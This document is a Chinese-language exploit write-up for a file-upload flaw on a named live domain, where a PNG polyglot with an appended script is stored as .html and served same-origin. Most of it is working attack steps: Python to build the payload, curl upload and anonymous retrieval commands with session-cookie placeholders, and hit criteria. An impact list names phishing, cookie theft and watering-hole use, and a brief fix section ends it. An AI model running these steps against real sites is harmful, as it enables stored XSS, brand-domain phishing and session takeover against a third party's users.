# /frontend-api/uploadfile 内容判型 + 后缀原样保留 → PNG polyglot 以 .html 落盘并在品牌域匿名渲染

## 一句话
上传接口只校验「文件内容是不是一张合法 raster 图片」，但把客户端提交的文件名后缀**原样**用于落盘与静态托管；把 `<script>` 追加在合法 1x1 PNG 尾部做成 polyglot、文件名给 `.html`，即可得到匿名可读、`Content-Type: text/html`、正文逐字节原样（含脚本）的同源 HTML 页。产物同时在本机非标端口与品牌主域可读。

## 指纹 / 定位
- 会员端静态资源目录：`/images/receiptFile/<YYYYMMDD>/<HHMMSS>_<8hex>.<ext>`
- 上传接口：`POST /frontend-api/uploadfile`（`multipart/form-data`，单字段 `file`）
- 会话：Cookie `share-session=<...>; share-device=<...>`（普通账号即可，自助注册；无需管理员）
- 响应信封：`{"code":1,"data":{"filePath":"/images/receiptFile/...","type":"receiptFile"},"msg":"上传成功"}`；失败 `{"code":0,"msg":"只允许上传图片文件"}`
- 回读侧：38300 为静态直出；品牌域（本例 `sora.ppchat.vip`）反代同一静态目录，`server: Caddy`

## 前置条件
1. 一个普通登录态（`share-session` + `share-device`），**不需要任何管理权限**。
2. 无需服务器侧配置、无需已知路径、无需目录列举（目录列举返回 200/0B 空体，不可用）。
3. 全程 `curl --noproxy '*'` 直连（走本机/平台代理会改写 multipart 或导致 TLS 失败，是本类目标最大假阴性来源）。

## 步骤 0：构造 1x1 PNG 与 polyglot

```python
import struct, zlib

def chunk(t, d):
    return struct.pack('>I', len(d)) + t + d + struct.pack('>I', zlib.crc32(t + d) & 0xffffffff)

png = (b'\x89PNG\r\n\x1a\n'
       + chunk(b'IHDR', struct.pack('>IIBBBBB', 1, 1, 8, 0, 0, 0, 0))
       + chunk(b'IDAT', zlib.compress(b'\x00\x00'))
       + chunk(b'IEND', b''))

payload = png + b'\n<script>alert(document.domain+"|zz96381poly")</script>\n'
open('poly.html', 'wb').write(payload)
print(len(payload))   # 本例 126B
```

要点：PNG 的 IHDR/IDAT/IEND 必须完整合法（服务端会真正解码），脚本**追加在 IEND 之后**，不影响解码器判型。

## 步骤 1：先做三发判型矩阵（确认校验语义，避免误判）

| # | 内容 | filename | part Content-Type | 期望 |
|---|------|----------|-------------------|------|
| S1 | 真实 1x1 PNG | `x.html` | `image/png` | **200 code=1**，`filePath` 保留 `.html` |
| S2 | 16B ASCII `AAAAAAAAAAAAAAAA` | `x.png` | `image/png` | 200 `code=0 只允许上传图片文件` |
| S3 | 合法 SVG | `x.svg` | `image/svg+xml` | 200 `code=0 只允许上传图片文件` |

判读：
- S1 证明「扩展名与内容冲突时内容胜出，且后缀原样保留」；
- S2 证明服务端**真的解码校验内容**，不是只信任客户端 `Content-Type`（因此「改 MIME 头」这条常规绕过在此无效）；
- S3 证明只接受 raster，SVG 主动内容面被否证——**绕过的唯一入口就是「合法图片容器 + 原始后缀」**。

## 步骤 2：上传 polyglot

```bash
curl -sS --noproxy '*' -X POST 'http://<IP>:38300/frontend-api/uploadfile' \
  -H 'Cookie: share-session=<普通账号>; share-device=<设备串>' \
  -F 'file=@poly.html;filename=zz96381poly.html;type=image/png'
```

命中回显：

```json
{"code":1,"data":{"filePath":"/images/receiptFile/20261112/20261112085700_ac489645.html","type":"receiptFile"},"msg":"上传成功"}
```

## 步骤 3：零凭据匿名回读（决定性判据）

```bash
# 3a 非标端口静态直出
curl -sS --noproxy '*' -D h1.txt -o out1.bin \
  'http://<IP>:38300/images/receiptFile/20261112/20261112085700_ac489645.html'
md5sum out1.bin poly.html

# 3b 品牌主域同路径（HTTP/2）
curl -sS --noproxy '*' --http2 -D h2.txt -o out2.bin \
  'https://sora.ppchat.vip/images/receiptFile/20261112/20261112085700_ac489645.html'
md5sum out2.bin poly.html
```

命中判据（三条必须同时满足）：
1. 两次回读均 `200`，且**不带任何 Cookie / Authorization**；
2. 响应头 `Content-Type: text/html; charset=utf-8`（品牌域 `server: Caddy`）；
3. 响应体 **md5 与源 polyglot 完全一致**（本例 `1a887315e14cf29e542398fdd99709e8`），尾部 `<script>` 原样未转义、未剥离。

任一条不成立即不成立：若为 `application/octet-stream`、带 `Content-Disposition: attachment`、脚本被转义/剥离、或 md5 不一致，则只是普通图片上传，不能升级为内容投放面。

## 判据与边界（负面结论一并记录）
- 目录列举不可用：`GET /images/receiptFile/<date>/` → 200 / Content-Length: 0（空体），必须靠上传回显的 `filePath` 定位，不要浪费字典。
- 旧上传目录：`GET /public/uploads/20250415/` → 403 Forbidden（与本路径无关）。
- SVG 面已否证（S3 被拒），不要再试 SVG/HTML 改名等「非 raster」路线；本漏洞的根因是「内容判型与后缀保留两套逻辑脱节」，不是 MIME 欺骗。
- 不要走代理复测：multipart 会被改写/截断，回读也会拿到中间层响应。

## 影响
任意普通用户（含自助注册低权限账号）可上传任意 HTML/JS，产物挂在品牌主域下匿名访问，且与业务站同源。可用于：
- 品牌域钓鱼页 / 内容伪造（URL 属主域，可信度高）；
- 若会话 cookie 为同域 cookie，可被页面内脚本读取/外带，进而接管同域会话；
- 水坑、诱导下载、绕过品牌内容审核。

## 修复要点（供复核）
1. 落盘后缀由服务端按解码结果固定生成（PNG→`.png`），禁止采用客户端文件名后缀；
2. 静态目录强制 `Content-Type` 为图片类型并加 `Content-Disposition: attachment` / `X-Content-Type-Options: nosniff`；
3. 对上传内容做二次转码（剥离尾部附加数据）而非仅解码判头。